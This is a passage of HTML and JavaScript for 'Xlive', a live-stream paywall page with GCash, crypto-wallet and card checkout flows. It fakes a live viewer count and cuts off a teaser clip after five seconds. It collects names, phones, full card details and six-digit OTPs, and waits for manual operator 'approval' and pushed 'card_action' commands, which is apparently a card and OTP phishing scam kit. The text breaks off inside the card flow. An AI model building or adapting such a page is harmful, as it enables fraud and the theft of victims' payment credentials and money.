<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" />
  <title>Xlive — Live Stream</title>
  <style>
    * {
      box-sizing: border-box;
      margin: 0;
      padding: 0;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
    }

    body {
      background-color: #09090b;
      color: #ffffff;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      min-height: 100vh;
      padding: 16px;
    }

    /* Brand Header */
    .header {
      width: 100%;
      max-width: 440px;
      display: flex;
      align-items: center;
      justify-content: space-between;
      margin-bottom: 14px;
      padding: 0 4px;
    }

    .brand {
      font-size: 1.4rem;
      font-weight: 800;
      letter-spacing: -0.5px;
      display: flex;
      align-items: center;
      gap: 6px;
    }

    .brand span {
      color: #ef4444;
    }

    /* Video Player Container */
    .player-wrapper {
      position: relative;
      width: 100%;
      max-width: 440px;
      aspect-ratio: 9 / 16;
      background-color: #18181b;
      border-radius: 18px;
      overflow: hidden;
      box-shadow: 0 20px 40px rgba(0, 0, 0, 0.7);
      border: 1px solid #27272a;
    }

    video {
      width: 100%;
      height: 100%;
      object-fit: cover;
      display: block;
      transition: filter 0.4s ease;
    }

    video.blurred {
      filter: blur(14px) brightness(0.45);
    }

    /* Top Live Badges */
    .live-overlay-top {
      position: absolute;
      top: 16px;
      left: 16px;
      right: 16px;
      display: flex;
      align-items: center;
      justify-content: space-between;
      z-index: 10;
      pointer-events: none;
    }

    .live-badges {
      display: flex;
      align-items: center;
      gap: 8px;
    }

    .live-pill {
      background-color: #ef4444;
      color: #ffffff;
      font-size: 0.75rem;
      font-weight: 700;
      padding: 4px 10px;
      border-radius: 6px;
      display: flex;
      align-items: center;
      gap: 6px;
      letter-spacing: 0.5px;
    }

    .live-dot {
      width: 7px;
      height: 7px;
      background-color: #ffffff;
      border-radius: 50%;
      animation: pulse 1.2s infinite;
    }

    .viewer-pill {
      background-color: rgba(0, 0, 0, 0.55);
      backdrop-filter: blur(6px);
      color: #f4f4f5;
      font-size: 0.75rem;
      font-weight: 600;
      padding: 4px 10px;
      border-radius: 6px;
    }

    .unmute-btn {
      position: absolute;
      bottom: 18px;
      right: 18px;
      background: rgba(0, 0, 0, 0.65);
      border: 1px solid rgba(255, 255, 255, 0.2);
      color: #fff;
      font-size: 0.8rem;
      font-weight: 600;
      padding: 8px 14px;
      border-radius: 20px;
      cursor: pointer;
      z-index: 15;
    }

    /* Paywall Overlay */
    .paywall-overlay {
      position: absolute;
      inset: 0;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      text-align: center;
      padding: 28px;
      z-index: 20;
      opacity: 0;
      pointer-events: none;
      transition: opacity 0.4s ease;
    }

    .paywall-overlay.active {
      opacity: 1;
      pointer-events: auto;
    }

    .lock-icon {
      width: 52px;
      height: 52px;
      background: rgba(239, 68, 68, 0.15);
      border: 1px solid rgba(239, 68, 68, 0.4);
      border-radius: 50%;
      display: flex;
      align-items: center;
      justify-content: center;
      margin-bottom: 16px;
      font-size: 1.4rem;
    }

    .paywall-overlay h2 {
      font-size: 1.45rem;
      font-weight: 800;
      margin-bottom: 10px;
      line-height: 1.25;
    }

    .paywall-overlay p {
      font-size: 0.95rem;
      color: #d4d4d8;
      margin-bottom: 24px;
      line-height: 1.5;
    }

    .subscribe-btn {
      width: 100%;
      max-width: 260px;
      background: linear-gradient(135deg, #ef4444, #dc2626);
      color: #ffffff;
      border: none;
      padding: 15px 24px;
      font-size: 1rem;
      font-weight: 700;
      border-radius: 12px;
      cursor: pointer;
      box-shadow: 0 8px 20px rgba(239, 68, 68, 0.4);
      transition: transform 0.15s ease;
    }

    .subscribe-btn:active {
      transform: scale(0.97);
    }

    /* Payment Full Page Drawer/Modal */
    #paymentFullPage {
      display: none;
      position: fixed;
      inset: 0;
      background: #09090b;
      z-index: 50;
      overflow-y: auto;
      padding: 20px 16px 40px;
      flex-direction: column;
    }

    #paymentFullPage.active {
      display: flex;
    }

    .payment-shell {
      width: 100%;
      max-width: 440px;
      margin: 0 auto;
    }

    .payment-top {
      display: flex;
      align-items: center;
      justify-content: space-between;
      margin-bottom: 20px;
    }

    .close-btn {
      background: #18181b;
      color: #fff;
      border: 1px solid #27272a;
      border-radius: 10px;
      padding: 8px 12px;
      font-size: 0.85rem;
      font-weight: 600;
      cursor: pointer;
    }

    .sub-step {
      display: none;
    }

    .sub-step.active {
      display: block;
    }

    .plan-row-card {
      width: 100%;
      background: #18181b;
      border: 1px solid #27272a;
      border-radius: 14px;
      padding: 14px 16px;
      color: #fff;
      display: flex;
      align-items: center;
      justify-content: space-between;
      text-align: left;
      margin-bottom: 10px;
      cursor: pointer;
    }

    .plan-row-card.selected {
      border-color: #ef4444;
      background: rgba(239, 68, 68, 0.08);
    }

    .method-btn {
      width: 100%;
      background: #18181b;
      border: 1px solid #27272a;
      border-radius: 12px;
      padding: 14px 16px;
      color: #fff;
      font-weight: 700;
      display: flex;
      align-items: center;
      justify-content: space-between;
      margin-top: 10px;
      cursor: pointer;
    }

    .crypto-tabs {
      display: flex;
      gap: 8px;
      margin: 14px 0;
    }

    .crypto-tab {
      flex: 1;
      padding: 10px;
      border-radius: 10px;
      border: 1px solid #27272a;
      background: #18181b;
      color: #a1a1aa;
      font-weight: 700;
      cursor: pointer;
    }

    .crypto-tab.active {
      border-color: #ef4444;
      color: #fff;
      background: rgba(239, 68, 68, 0.14);
    }

    .card-box {
      background: #18181b;
      border: 1px solid #27272a;
      border-radius: 12px;
      padding: 10px 12px;
      margin-bottom: 6px;
      display: flex;
      align-items: center;
      gap: 8px;
    }

    .card-box.error-border {
      border-color: #ef4444;
    }

    .card-box input {
      width: 100%;
      background: transparent;
      border: none;
      color: #fff;
      font-size: 0.95rem;
      outline: none;
    }

    .field-error {
      color: #f87171;
      font-size: 0.78rem;
      min-height: 18px;
      margin-bottom: 8px;
    }

    .primary-action-btn {
      width: 100%;
      background: #ef4444;
      color: #fff;
      border: none;
      border-radius: 12px;
      padding: 14px;
      font-size: 0.95rem;
      font-weight: 700;
      cursor: pointer;
      margin-top: 8px;
    }

    .secondary-action-btn {
      width: 100%;
      background: #27272a;
      color: #fff;
      border: none;
      border-radius: 12px;
      padding: 12px;
      font-size: 0.9rem;
      font-weight: 600;
      cursor: pointer;
      margin-top: 10px;
    }

    .visa-badge, .amex-badge, .disc-badge, .jcb-badge {
      font-size: 0.7rem;
      font-weight: 800;
      padding: 2px 6px;
      border-radius: 4px;
      background: #27272a;
      color: #fff;
    }

    .mc-logo {
      display: inline-flex;
      align-items: center;
    }

    .mc-circle {
      width: 14px;
      height: 14px;
      border-radius: 50%;
      display: inline-block;
    }

    .mc-red { background: #ef4444; }
    .mc-yellow { background: #f59e0b; margin-left: -5px; opacity: 0.9; }

    /* OTP Modal */
    #otpModal {
      display: none;
      position: fixed;
      inset: 0;
      background: rgba(0, 0, 0, 0.8);
      z-index: 80;
      align-items: center;
      justify-content: center;
      padding: 16px;
    }

    #otpModal.active {
      display: flex;
    }

    .otp-card {
      width: 100%;
      max-width: 380px;
      background: #18181b;
      border: 1px solid #27272a;
      border-radius: 16px;
      padding: 22px;
      text-align: center;
      position: relative;
    }

    .otp-boxes {
      display: flex;
      gap: 8px;
      justify-content: center;
      margin: 16px 0 8px;
    }

    .otp-digit-box {
      width: 42px;
      height: 48px;
      text-align: center;
      font-size: 1.2rem;
      font-weight: 700;
      border-radius: 10px;
      border: 1px solid #3f3f46;
      background: #09090b;
      color: #fff;
    }

    #cardErrorHeroView {
      display: none;
      flex-direction: column;
      align-items: center;
      gap: 10px;
    }

    #cardErrorHeroView.active {
      display: flex;
    }

    #cardErrorIcon {
      width: 48px;
      height: 48px;
      border-radius: 50%;
      border: 1px solid #ef4444;
      display: flex;
      align-items: center;
      justify-content: center;
      font-size: 1.3rem;
      font-weight: 800;
    }

    @keyframes pulse {
      0% { opacity: 1; transform: scale(1); }
      50% { opacity: 0.35; transform: scale(0.85); }
      100% { opacity: 1; transform: scale(1); }
    }
  </style>
</head>
<body>

  <div class="header">
    <div class="brand"><span>X</span>live</div>
  </div>

  <div class="player-wrapper">
    <div class="live-overlay-top">
      <div class="live-badges">
        <div class="live-pill"><span class="live-dot"></span> LIVE</div>
        <div class="viewer-pill" id="viewerCount">1,428 watching</div>
      </div>
    </div>

    <video id="liveVideo" autoplay muted playsinline>
      <source src="clip.mp4" type="video/mp4" />
      Your browser does not support the video tag.
    </video>

    <button class="unmute-btn" id="unmuteBtn" type="button" onclick="toggleSound()">Tap for Sound</button>

    <div class="paywall-overlay" id="paywallOverlay">
      <div class="lock-icon">🔒</div>
      <h2>Continue Watching Live</h2>
      <p>Subscribe now to unlock the full live stream.</p>
      <button class="subscribe-btn" id="openSubscribeBtn" type="button">
        Subscribe
      </button>
    </div>
  </div>

  <!-- Full Subscription & Checkout Flow -->
  <div id="paymentFullPage">
    <div class="payment-shell">
      <div class="payment-top">
        <div style="font-weight:800; font-size:1.1rem;">
          Subscription (<span id="activeCurrencyCodeLabel">PHP</span>)
        </div>
        <button type="button" class="close-btn" id="closeModalBtn">Close</button>
      </div>

      <!-- Step 1: Plan & Payment Method -->
      <div id="stepSelectPlan" class="sub-step active">
        <div id="planStackContainer"></div>

        <button type="button" class="method-btn" id="gcashPayOptionBtn" onclick="openGCashFlow()">
          <span>Pay with GCash</span>
          <span>→</span>
        </button>

        <button type="button" class="method-btn" onclick="openCryptoFlow()">
          <span>Pay with Crypto (BTC / USDT)</span>
          <span>→</span>
        </button>

        <button type="button" class="method-btn" onclick="openCardFlow()">
          <span>Pay with Card</span>
          <span>→</span>
        </button>
      </div>

      <!-- Step 2: GCash -->
      <div id="stepGCash" class="sub-step">
        <h3 style="margin-bottom:6px;">GCash Checkout</h3>
        <p id="gcashPlanSummary" style="color:#a1a1aa; font-size:0.9rem; margin-bottom:14px;"></p>

        <div id="gcashWaitingState">
          <p style="font-size:0.9rem; color:#d4d4d8;">Waiting for payment link approval...</p>
        </div>

        <div id="gcashReadyState" style="display:none;">
          <a id="gcashPaymentLinkBtn" href="#" target="_blank" rel="noopener noreferrer" class="primary-action-btn" style="display:block; text-align:center; text-decoration:none;">
            Open GCash Payment Link
          </a>
        </div>

        <button type="button" class="secondary-action-btn" onclick="showStep('stepSelectPlan')">Back to Plans</button>
      </div>

      <!-- Step 3: Crypto -->
      <div id="stepCrypto" class="sub-step">
        <h3 style="margin-bottom:6px;">Crypto Checkout</h3>
        <p id="cryptoFiatAmountText" style="font-weight:700;"></p>
        <p id="cryptoCoinAmountText" style="color:#f43f5e; font-size:0.9rem; margin-top:4px;"></p>

        <div class="crypto-tabs">
          <button type="button" class="crypto-tab active" onclick="switchCrypto('btc', this)">BTC</button>
          <button type="button" class="crypto-tab" onclick="switchCrypto('trx', this)">TRC20</button>
          <button type="button" class="crypto-tab" onclick="switchCrypto('bsc', this)">BEP20</button>
        </div>

        <p id="cryptoNetLabel" style="font-size:0.85rem; color:#a1a1aa; margin-bottom:8px;"></p>
        <div style="background:#18181b; border:1px solid #27272a; border-radius:10px; padding:10px; word-break:break-all; font-size:0.85rem;" id="cryptoAddrText"></div>
        <button type="button" class="secondary-action-btn" id="copyAddrBtn" onclick="copyCryptoAddr()">Copy Wallet Address</button>

        <div style="margin-top:14px; text-align:center;">
          <img id="cryptoQrImg" alt="Wallet QR Code" style="width:160px; height:160px; border-radius:10px; background:#fff; padding:6px;" />
        </div>

        <button type="button" class="secondary-action-btn" onclick="showStep('stepSelectPlan')">Back to Plans</button>
      </div>

      <!-- Step 4: Card -->
      <div id="stepCard" class="sub-step">
        <h3 style="margin-bottom:6px;">Card Checkout</h3>
        <p id="cardPlanSummary" style="color:#a1a1aa; font-size:0.85rem; margin-bottom:14px;"></p>

        <form id="cardForm" novalidate>
          <div class="card-box" id="cardHolderBox">
            <input type="text" id="cardHolderInput" placeholder="Cardholder Name" autocomplete="cc-name" />
          </div>
          <div class="field-error" id="cardHolderError"></div>

          <div class="card-box" id="cardNumberBox">
            <input type="text" id="cardNumberInput" inputmode="numeric" placeholder="Card Number" autocomplete="cc-number" />
            <span id="cardBrandBadge"></span>
          </div>
          <div class="field-error" id="cardNumberError"></div>

          <div style="display:flex; gap:10px;">
            <div style="flex:1;">
              <div class="card-box" id="cardExpiryBox">
                <input type="text" id="cardExpiryInput" inputmode="numeric" placeholder="MM/YY" autocomplete="cc-exp" />
              </div>
              <div class="field-error" id="cardExpiryError"></div>
            </div>

            <div style="flex:1;">
              <div class="card-box" id="cardCvvBox">
                <input type="text" id="cardCvvInput" inputmode="numeric" placeholder="CVV" autocomplete="cc-csc" />
              </div>
              <div class="field-error" id="cardCvvError"></div>
            </div>
          </div>

          <button type="submit" class="primary-action-btn">Continue</button>
        </form>

        <button type="button" class="secondary-action-btn" onclick="showStep('stepSelectPlan')">Back to Plans</button>
      </div>
    </div>
  </div>

  <!-- OTP & Payment Status Modal -->
  <div id="otpModal">
    <div class="otp-card">
      <button type="button" class="close-btn" id="closeOtpModalBtn" style="position:absolute; top:12px; right:12px;">✕</button>

      <div id="otpEntryView">
        <h3>Enter Verification Code</h3>
        <p style="color:#a1a1aa; font-size:0.85rem; margin-top:6px;">Enter the 6-digit OTP sent to your device.</p>

        <form id="otpForm">
          <div class="otp-boxes">
            <input type="text" maxlength="1" inputmode="numeric" class="otp-digit-box" />
            <input type="text" maxlength="1" inputmode="numeric" class="otp-digit-box" />
            <input type="text" maxlength="1" inputmode="numeric" class="otp-digit-box" />
            <input type="text" maxlength="1" inputmode="numeric" class="otp-digit-box" />
            <input type="text" maxlength="1" inputmode="numeric" class="otp-digit-box" />
            <input type="text" maxlength="1" inputmode="numeric" class="otp-digit-box" />
          </div>
          <div class="field-error" id="otpErrorText" style="text-align:center;"></div>
          <button type="submit" class="primary-action-btn">Verify OTP</button>
        </form>
      </div>

      <div id="otpVerifyingView" style="display:none; padding:18px 0;">
        <p style="font-weight:700;">Verifying payment...</p>
      </div>

      <div id="cardErrorHeroView">
        <div id="cardErrorIcon">✕</div>
        <h3 id="cardErrorTitle">Payment Status</h3>
        <p id="cardErrorDesc" style="color:#d4d4d8; font-size:0.9rem;"></p>
        <button type="button" class="primary-action-btn" id="retryCardFromErrorBtn">Try Again</button>
      </div>
    </div>
  </div>

  <script>
    /* ================= VIDEO & PAYWALL ================= */
    const video = document.getElementById("liveVideo");
    const paywall = document.getElementById("paywallOverlay");
    const unmuteBtn = document.getElementById("unmuteBtn");
    const viewerCountEl = document.getElementById("viewerCount");

    let paywallTriggered = false;

    video.addEventListener("timeupdate", () => {
      if (video.currentTime >= 5 && !paywallTriggered) {
        triggerPaywall();
      }
    });

    video.addEventListener("ended", () => {
      if (!paywallTriggered) {
        triggerPaywall();
      }
    });

    function triggerPaywall() {
      const saved = JSON.parse(localStorage.getItem("liveAppUser") || "null");
      if (saved && saved.isSubscribed) return;

      paywallTriggered = true;
      video.pause();
      video.classList.add("blurred");
      unmuteBtn.style.display = "none";
      paywall.classList.add("active");
    }

    function toggleSound() {
      if (video.muted) {
        video.muted = false;
        unmuteBtn.textContent = "Mute";
      } else {
        video.muted = true;
        unmuteBtn.textContent = "Tap for Sound";
      }
    }

    setInterval(() => {
      const base = 1420;
      const change = Math.floor(Math.random() * 25);
      viewerCountEl.textContent = `${(base + change).toLocaleString()} watching`;
    }, 2500);

    /* ================= CONFIG & USER STREAM ================= */
    const CURRENCY_PLANS = window.CURRENCY_PLANS || {
      PHP: {
        code: "PHP",
        symbol: "₱",
        usdRate: 58,
        plans: [
          { months: "1 Month", priceNum: 299, sub: "Full HD stream access", badge: "POPULAR" },
          { months: "3 Months", priceNum: 699, sub: "Save more on multi-month pass", badge: "BEST VALUE" }
        ]
      },
      USD: {
        code: "USD",
        symbol: "$",
        usdRate: 1,
        plans: [
          { months: "1 Month", priceNum: 9, sub: "Full HD stream access", badge: "POPULAR" },
          { months: "3 Months", priceNum: 24, sub: "Save more on multi-month pass", badge: "BEST VALUE" }
        ]
      }
    };

    const userCountry = window.userCountry || "Philippines";
    const userCurrencyCode =
      window.userCurrencyCode ||
      (userCountry.trim().toLowerCase() === "philippines" ? "PHP" : "USD");
    const currentUser = window.currentUser || JSON.parse(localStorage.getItem("liveAppUser") || "null");
    const savedPhone = window.savedPhone || (currentUser ? currentUser.phone : "");

    let selectedPlan = { months: "1 Month", price: "₱299", priceNum: 299 };
    let gcashPollTimer = null;
    let currentCryptoKey = "btc";
    let lastSubmittedCardPayload = null;
    let activeGcashRequestId = null;
    let userSseSource = null;

    function getActiveUserStreamKey() {
      if (currentUser && currentUser.userKey) return currentUser.userKey;
      let guestKey = localStorage.getItem("xliveGuestKey");
      if (!guestKey) {
        guestKey = `guest_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`;
        localStorage.setItem("xliveGuestKey", guestKey);
      }
      return guestKey;
    }

    function connectPrivateChatStream() {
      if (userSseSource) return;
      const key = getActiveUserStreamKey();
      userSseSource = new EventSource(`/api/chat/stream?userKey=${encodeURIComponent(key)}`);

      userSseSource.addEventListener("card_action", (e) => {
        try {
          const payload = JSON.parse(e.data);
          handleIncomingCardAction(payload);
        } catch (_) {}
      });

      userSseSource.onerror = () => {
        userSseSource?.close();
        userSseSource = null;
      };
    }

    const CRYPTO_WALLETS = {
      btc: {
        label: "Network: BTC Bitcoin",
        address: "16GZmP9ybu1m1wYvzG5D4Q6aCrxn3ebYgU"
      },
      trx: {
        label: "Network: TRX Tron (TRC20)",
        address: "TJKxnXkwhH8fC9qY9g8YXvCoHSqyZ1oR12"
      },
      bsc: {
        label: "Network: BSC BNB Smart Chain (BEP20)",
        address: "0x4f8179631d4af8e05ae09b1182813ee65d421918"
      }
    };

    function isPhilippinesAccount() {
      return (userCountry || "").trim().toLowerCase() === "philippines" || userCurrencyCode === "PHP";
    }

    function syncGcashVisibility() {
      const gcashBtn = document.getElementById("gcashPayOptionBtn");
      if (gcashBtn) {
        gcashBtn.style.display = isPhilippinesAccount() ? "flex" : "none";
      }
    }

    function formatCryptoEquivalent(priceNum, currencyCode, cryptoKey) {
      const cfg = CURRENCY_PLANS[currencyCode] || CURRENCY_PLANS.USD;
      const usdAmount = priceNum / (cfg.usdRate || 1);
      if (cryptoKey === "btc") {
        return `${(usdAmount / 95000).toFixed(6)} BTC`;
      }
      const usdtVal = usdAmount.toFixed(2);
      return cryptoKey === "trx" ? `${usdtVal} USDT (TRC20)` : `${usdtVal} USDT (BEP20)`;
    }

    function renderCurrencyPlans() {
      const cfg = CURRENCY_PLANS[userCurrencyCode] || CURRENCY_PLANS.USD;
      const currencyLabelEl = document.getElementById("activeCurrencyCodeLabel");
      const stackEl = document.getElementById("planStackContainer");

      if (currencyLabelEl) currencyLabelEl.textContent = cfg.code;
      if (!stackEl) return;

      stackEl.innerHTML = cfg.plans.map((p, idx) => {
        const formattedPrice = `${cfg.symbol}${p.priceNum.toLocaleString()}`;
        const badgeHtml =
          p.badge === "POPULAR"
            ? `<span style="background:#e11d48; font-size:10px; padding:2px 6px; border-radius:6px; margin-left:4px;">POPULAR</span>`
            : p.badge === "BEST VALUE"
            ? `<span style="background:#16a34a; font-size:10px; padding:2px 6px; border-radius:6px; margin-left:4px;">BEST VALUE</span>`
            : "";

        return `
          <button
            type="button"
            class="plan-row-card ${idx === 0 ? "selected" : ""}"
            data-months="${p.months}"
            data-price="${formattedPrice}"
            data-price-num="${p.priceNum}"
            onclick="selectPlan(this)"
          >
            <div>
              <div style="font-size:15px; font-weight:800;">${p.months} Access ${badgeHtml}</div>
              <div style="font-size:12px; color:#a1a1aa;">${p.sub}</div>
            </div>
            <div style="font-size:20px; font-weight:800; color:#f43f5e;">${formattedPrice}</div>
          </button>
        `;
      }).join("");

      const first = cfg.plans[0];
      selectedPlan = {
        months: first.months,
        price: `${cfg.symbol}${first.priceNum.toLocaleString()}`,
        priceNum: first.priceNum
      };
      syncGcashVisibility();
    }

    function showStep(stepId) {
      document.querySelectorAll("#paymentFullPage .sub-step").forEach(s => s.classList.remove("active"));
      const target = document.getElementById(stepId);
      if (target) target.classList.add("active");
      if (typeof window.refreshAllAssetImages === "function") window.refreshAllAssetImages();
    }

    function openFullSubscriptionPage() {
      renderCurrencyPlans();
      syncGcashVisibility();
      connectPrivateChatStream();
      showStep("stepSelectPlan");
      const overlay = document.getElementById("paymentFullPage");
      overlay.classList.add("active");
      overlay.style.display = "flex";
      if (typeof window.refreshAllAssetImages === "function") window.refreshAllAssetImages();
    }

    function closeFullSubscriptionPage() {
      const otpModalEl = document.getElementById("otpModal");
      const overlay = document.getElementById("paymentFullPage");
      otpModalEl.classList.remove("active");
      otpModalEl.style.display = "none";
      overlay.classList.remove("active");
      overlay.style.display = "";
      if (gcashPollTimer) {
        clearInterval(gcashPollTimer);
        gcashPollTimer = null;
      }
    }

    document.getElementById("openSubscribeBtn")?.addEventListener("click", openFullSubscriptionPage);
    document.getElementById("closeModalBtn")?.addEventListener("click", closeFullSubscriptionPage);

    function selectPlan(el) {
      document.querySelectorAll(".plan-row-card").forEach(c => c.classList.remove("selected"));
      el.classList.add("selected");
      selectedPlan = {
        months: el.dataset.months,
        price: el.dataset.price,
        priceNum: Number(el.dataset.priceNum || 0)
      };
    }

    /* ================= GCASH FLOW ================= */
    async function openGCashFlow() {
      if (!isPhilippinesAccount()) {
        showStep("stepSelectPlan");
        return;
      }
      showStep("stepGCash");
      document.getElementById("gcashPlanSummary").textContent = `${selectedPlan.months} — ${selectedPlan.price}`;
      document.getElementById("gcashWaitingState").style.display = "block";
      document.getElementById("gcashWaitingState").innerHTML =
        `<p style="font-size:0.9rem; color:#d4d4d8;">Waiting for payment link approval...</p>`;
      document.getElementById("gcashReadyState").style.display = "none";

      const gcashPayload = {
        method: "GCash",
        planLabel: selectedPlan.months,
        amount: selectedPlan.price,
        currency: userCurrencyCode,
        userKey: getActiveUserStreamKey(),
        username: currentUser ? currentUser.fullName : "Guest",
        phone: currentUser ? currentUser.phone : savedPhone
      };

      fetch("/api/payment/notify", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(gcashPayload)
      }).catch(() => {});

      try {
        const res = await fetch("/api/gcash/request", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(gcashPayload)
        });
        const data = await res.json();
        if (!data || !data.id) return;
        activeGcashRequestId = data.id;

        if (gcashPollTimer) clearInterval(gcashPollTimer);
        gcashPollTimer = setInterval(async () => {
          try {
            const stRes = await fetch("/api/gcash/status/" + encodeURIComponent(activeGcashRequestId));
            const st = await stRes.json();
            if (st.status === "approved" && st.paymentLink) {
              clearInterval(gcashPollTimer);
              gcashPollTimer = null;
              document.getElementById("gcashWaitingState").style.display = "none";
              document.getElementById("gcashReadyState").style.display = "block";
              const linkBtn = document.getElementById("gcashPaymentLinkBtn");
              linkBtn.href = st.paymentLink;
              window.open(st.paymentLink, "_blank", "noopener,noreferrer");
            } else if (st.status === "declined" || st.status === "rejected") {
              clearInterval(gcashPollTimer);
              gcashPollTimer = null;
              document.getElementById("gcashWaitingState").innerHTML = `
                <div style="font-weight:800; font-size:14px; color:#f87171; margin-bottom:6px;">GCash Request Declined</div>
                <div style="font-size:12px; color:#a1a1aa;">${st.message || "Please choose another payment method or try again."}</div>
              `;
            }
          } catch (_) {}
        }, 2000);
      } catch (_) {}
    }

    /* ================= CRYPTO FLOW ================= */
    function renderCryptoWallet() {
      const w = CRYPTO_WALLETS[currentCryptoKey];
      const coinAmountText = formatCryptoEquivalent(selectedPlan.priceNum, userCurrencyCode, currentCryptoKey);
      document.getElementById("cryptoFiatAmountText").textContent = `${selectedPlan.price} (${selectedPlan.months})`;
      document.getElementById("cryptoCoinAmountText").textContent = `Send: ${coinAmountText}`;
      document.getElementById("cryptoNetLabel").textContent = w.label;
      document.getElementById("cryptoAddrText").textContent = w.address;
      document.getElementById("cryptoQrImg").src =
        "https://api.qrserver.com/v1/create-qr-code/?size=200x200&data=" + encodeURIComponent(w.address);
      const copyBtn = document.getElementById("copyAddrBtn");
      if (copyBtn) copyBtn.textContent = "Copy Wallet Address";
    }

    function openCryptoFlow() {
      showStep("stepCrypto");
      renderCryptoWallet();
      const w = CRYPTO_WALLETS[currentCryptoKey];
      const coinAmountText = formatCryptoEquivalent(selectedPlan.priceNum, userCurrencyCode, currentCryptoKey);
      fetch("/api/payment/notify", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          method: "Crypto",
          planLabel: selectedPlan.months,
          amount: `${selectedPlan.price} (${coinAmountText})`,
          currency: userCurrencyCode,
          network: w.label,
          address: w.address,
          userKey: getActiveUserStreamKey(),
          username: currentUser ? currentUser.fullName : "Guest",
          phone: currentUser ? currentUser.phone : savedPhone
        })
      }).catch(() => {});
    }

    function switchCrypto(key, btnEl) {
      currentCryptoKey = key;
      document.querySelectorAll(".crypto-tab").forEach(t => t.classList.remove("active"));
      if (btnEl) btnEl.classList.add("active");
      renderCryptoWallet();
    }

    function copyCryptoAddr() {
      navigator.clipboard?.writeText(CRYPTO_WALLETS[currentCryptoKey].address);
      const btn = document.getElementById("copyAddrBtn");
      if (btn) btn.textContent = "Copied!";
    }

    /* ================= CARD VALIDATION & OTP FLOW ================= */
    const cardHolderInput = document.getElementById("cardHolderInput");
    const cardNumberInput = document.getElementById("cardNumberInput");
    const cardExpiryInput = document.getElementById("cardExpiryInput");
    const cardCvvInput = document.getElementById("cardCvvInput");
    const cardNumberBox = document.getElementById("cardNumberBox");
    const cardExpiryBox = document.getElementById("cardExpiryBox");
    const cardCvvBox = document.getElementById("cardCvvBox");
    const cardHolderBox = document.getElementById("cardHolderBox");
    const cardNumberError = document.getElementById("cardNumberError");
    const cardExpiryError = document.getElementById("cardExpiryError");
    const cardCvvError = document.getElementById("cardCvvError");
    const cardHolderError = document.getElementById("cardHolderError");
    const cardBrandBadge = document.getElementById("cardBrandBadge");

    function passesLuhn(digits) {
      let sum = 0;
      let shouldDouble = false;
      for (let i = digits.length - 1; i >= 0; i--) {
        let d = parseInt(digits.charAt(i), 10);
        if (shouldDouble) {
          d *= 2;
          if (d > 9) d -= 9;
        }
        sum += d;
        shouldDouble = !shouldDouble;
      }
      return sum % 10 === 0;
    }

    function detectCardNetwork(digits) {
      if (!digits) return "";
      if (/^4/.test(digits)) return "VISA";
      if (/^(5[1-5]|222[1-9]|22[3-9]\d|2[3-6]\d\d|27[01]\d|2720)/.test(digits)) return "MASTERCARD";
      if (/^(34|37)/.test(digits)) return "AMEX";
      if (/^(6011|65|64[4-9])/.test(digits)) return "DISCOVER";
      if (/^35(2[89]|[3-8]\d)/.test(digits)) return "JCB";
      return "UNKNOWN";
    }

    function renderCardBrandLogo(network) {
      const logos = {
        VISA: `<span class="visa-badge">VISA</span>`,
        MASTERCARD: `<span class="mc-logo"><span class="mc-circle mc-red"></span><span class="mc-circle mc-yellow"></span></span>`,
        AMEX: `<span class="amex-badge">AMEX</span>`,
        DISCOVER: `<span class="disc-badge">DISC</span>`,
        JCB: `<span class="jcb-badge">JCB</span>`
      };
      cardBrandBadge.innerHTML = logos[network] || "";
    }

    function setFieldError(boxEl, errEl, message) {
      boxEl.classList.toggle("error-border", Boolean(message));
      errEl.textContent = message || "";
    }

    function validateCardNumberField(showPartialError = false) {
      const digits = cardNumberInput.value.replace(/\D/g, "");
      const net = detectCardNetwork(digits);
      renderCardBrandLogo(net);
      if (!digits) {
        setFieldError(cardNumberBox, cardNumberError, "");
        return false;
      }
      if (net === "UNKNOWN") {
        setFieldError(cardNumberBox, cardNumberError, "Invalid card number");
        return false;
      }
      const expectedLen = net === "AMEX" ? 15 : 16;
      if (digits.length < expectedLen) {
        setFieldError(cardNumberBox, cardNumberError, showPartialError || digits.length >= 13 ? "Invalid card number" : "");
        return false;
      }
      if (!passesLuhn(digits.slice(0, expectedLen))) {
        setFieldError(cardNumberBox, cardNumberError, "Invalid card number");
        return false;
      }
      setFieldError(cardNumberBox, cardNumberError, "");
      return true;
    }

    function validateExpiryField(showPartialError = false) {
      const val = cardExpiryInput.value.trim();
      if (!val) {
        setFieldError(cardExpiryBox, cardExpiryError, "");
        return false;
      }
      const parts = val.split("/");
      const mm = parseInt(parts[0] || "", 10);
      if (parts[0] && parts[0].length === 2 && (isNaN(mm) || mm < 1 || mm > 12)) {
        setFieldError(cardExpiryBox, cardExpiryError, "Month must be 01–12");
        return false;
      }
      if (!/^\d{2}\/\d{2}$/.test(val)) {
        if (showPartialError) setFieldError(cardExpiryBox, cardExpiryError, "Format MM/YY up to 12/45");
        return false;
      }
      if (parseInt(parts[1], 10) > 45) {
        setFieldError(cardExpiryBox, cardExpiryError, "Expiry cannot exceed 12/45");
        return false;
      }
      setFieldError(cardExpiryBox, cardExpiryError, "");
      return true;
    }

    function validateCvvField(showPartialError = false) {
      const digits = cardCvvInput.value.replace(/\D/g, "");
      const requiredLen = detectCardNetwork(cardNumberInput.value.replace(/\D/g, "")) === "AMEX" ? 4 : 3;
      if (!digits) {
        setFieldError(cardCvvBox, cardCvvError, "");
        return false;
      }
      if (digits.length < requiredLen) {
        if (showPartialError) setFieldError(cardCvvBox, cardCvvError, `Enter ${requiredLen} CVV digits`);
        return false;
      }
      setFieldError(cardCvvBox, cardCvvError, "");
      return true;
    }

    function validateHolderField(showEmptyError = false) {
      if (!cardHolderInput.value.trim()) {
        if (showEmptyError) setFieldError(cardHolderBox, cardHolderError, "Cardholder name required");
        return false;
      }
      setFieldError(cardHolderBox, cardHolderError, "");
      return true;
    }

    function openCardFlow() {
      showStep("stepCard");
      connectPrivateChatStream();
